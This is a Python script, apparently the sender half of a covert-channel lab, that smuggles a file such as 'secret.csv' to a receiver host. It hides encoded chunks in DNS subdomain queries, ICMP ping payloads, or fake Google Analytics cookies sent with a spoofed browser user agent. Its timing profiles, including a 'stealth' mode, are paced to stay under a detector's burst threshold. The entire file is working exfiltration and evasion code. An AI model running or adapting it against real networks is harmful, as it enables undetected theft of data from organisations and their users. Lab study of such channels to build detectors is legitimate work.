#!/usr/bin/env python3
"""Sender side of the covert-channel lab: sneaks a file to the receiver hidden inside
DNS lookups, ping packets, or web-browser cookies.

Run on the INSIDER VM as root, for example:
    sudo python3 exfil.py --channel dns --profile fast --receiver 192.168.232.148

Profiles:
    fast    = big chunks, no pause between them (quick but obvious)
    slow    = small, normal-looking chunks with a random ~1 s pause (sneaky but slow)
    stealth = DNS only: like slow but a ~4 s pause, so fewer than 20 names per minute
              (paced to stay under detector v2's burst threshold)

Each run appends one line to results/runs.csv (time, throughput, SHA-256 of the file sent).
"""
import argparse
import base64
import csv
import hashlib
import os
import random
import socket
import struct
import time
import urllib.request

from scapy.all import DNS, DNSQR, ICMP, IP, Raw, conf, sr1

conf.verb = 0

DOMAIN = "cdn-update.lab"
USER_AGENT = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"

# (chunk size in bytes, average pause in seconds)
PROFILES = {
    "dns": {"fast": (35, 0.0), "slow": (15, 1.0), "stealth": (15, 4.0)},
    "icmp": {"fast": (1000, 0.0), "slow": (48, 1.0)},   # 48 + 8 header = 56 bytes, same size as a normal Linux ping
    "http": {"fast": (600, 0.0), "slow": (60, 1.0)},
}


class Stats:
    def __init__(self):
        self.sent = 0       # messages sent, including retries
        self.retries = 0


def pause(delay):
    if delay:
        time.sleep(delay * random.uniform(0.5, 1.5))


# ---------- Channel 1: DNS - data hidden in the subdomain of a lookup ----------

def b32(data):
    return base64.b32encode(data).decode().rstrip("=").lower()


def dns_lookup(sock, receiver, name, stats, tries=3):
    query = bytes(DNS(id=random.randint(0, 65535), rd=1, qd=DNSQR(qname=name, qtype="A")))
    for _ in range(tries):
        stats.sent += 1
        sock.sendto(query, (receiver, 53))
        try:
            sock.recvfrom(512)
            return
        except socket.timeout:
            stats.retries += 1
    raise RuntimeError(f"no DNS answer for {name}")


def send_dns(receiver, chunks, run, delay, stats):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(2)
    dns_lookup(sock, receiver, f"s{len(chunks)}.{run}.{DOMAIN}", stats)
    for seq, chunk in enumerate(chunks):
        dns_lookup(sock, receiver, f"{seq}-{b32(chunk)}.{run}.{DOMAIN}", stats)
        pause(delay)
    dns_lookup(sock, receiver, f"end.{run}.{DOMAIN}", stats)


# ---------- Channel 2: ICMP - data hidden in the payload of ping packets ----------

def ping(receiver, payload, seq, stats, tries=3):
    packet = IP(dst=receiver) / ICMP(id=0x4D49, seq=seq & 0xFFFF) / Raw(payload)
    for _ in range(tries):
        stats.sent += 1
        if sr1(packet, timeout=2) is not None:
            return
        stats.retries += 1
    raise RuntimeError(f"no ping reply for packet {seq}")


def send_icmp(receiver, chunks, run, delay, stats):
    ping(receiver, b"STRT" + struct.pack("!I", len(chunks)) + run.encode(), 0, stats)
    for seq, chunk in enumerate(chunks):
        ping(receiver, b"DATA" + struct.pack("!I", seq) + chunk, seq + 1, stats)
        pause(delay)
    ping(receiver, b"END!" + run.encode(), len(chunks) + 1, stats)


# ---------- Channel 3: HTTP - data hidden in a Google-Analytics-looking cookie ----------

def http_get(receiver, path, cookie, stats, tries=3):
    request = urllib.request.Request(f"http://{receiver}{path}",
                                     headers={"User-Agent": USER_AGENT, "Cookie": cookie})
    for _ in range(tries):
        stats.sent += 1
        try:
            urllib.request.urlopen(request, timeout=3).read()
            return
        except OSError:
            stats.retries += 1
    raise RuntimeError(f"no HTTP answer for {path}")


def send_http(receiver, chunks, run, delay, stats):
    http_get(receiver, "/", f"_gid=S.{len(chunks)}.{run}", stats)
    for seq, chunk in enumerate(chunks):
        value = base64.urlsafe_b64encode(chunk).decode().rstrip("=")
        http_get(receiver, f"/news?page={seq % 20 + 1}", f"_ga=GA1.2.{seq}.{value}", stats)
        pause(delay)
    http_get(receiver, "/", f"_gid=E.{run}", stats)


SENDERS = {"dns": send_dns, "icmp": send_icmp, "http": send_http}


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--channel", required=True, choices=SENDERS)
    ap.add_argument("--profile", default="fast", choices=["fast", "slow", "stealth"])
    ap.add_argument("--receiver", required=True, help="IP address of the receiver VM")
    ap.add_argument("--file", default="secret.csv")
    ap.add_argument("--run", help="name for this run (default: <channel>-<profile>)")
    ap.add_argument("--results", default="results/runs.csv")
    args = ap.parse_args()

    run = args.run or f"{args.channel}-{args.profile}"
    if args.profile not in PROFILES[args.channel]:
        ap.error(f"the {args.profile} profile only exists for: "
                 + ", ".join(c for c, p in PROFILES.items() if args.profile in p))
    chunk_size, delay = PROFILES[args.channel][args.profile]
    with open(args.file, "rb") as f:
        data = f.read()
    chunks = [data[i:i + chunk_size] for i in range(0, len(data), chunk_size)]

    print(f"[{run}] sending {len(data)} bytes in {len(chunks)} chunks of {chunk_size} bytes ...")
    stats = Stats()
    start = time.time()
    SENDERS[args.channel](args.receiver, chunks, run, delay, stats)
    duration = time.time() - start

    row = {
        "run": run, "channel": args.channel, "profile": args.profile,
        "bytes": len(data), "chunk_size": chunk_size, "chunks": len(chunks),
        "messages_sent": stats.sent, "retries": stats.retries,
        "duration_s": round(duration, 2), "throughput_Bps": round(len(data) / duration, 1),
        "sha256": hashlib.sha256(data).hexdigest(),
    }
    os.makedirs(os.path.dirname(args.results) or ".", exist_ok=True)
    is_new = not os.path.exists(args.results)
    with open(args.results, "a", newline="") as f:
        writer = csv.DictWriter(f, fieldnames=row)
        if is_new:
            writer.writeheader()
        writer.writerow(row)
    for key, value in row.items():
        print(f"{key:>15}: {value}")


if __name__ == "__main__":
    main()
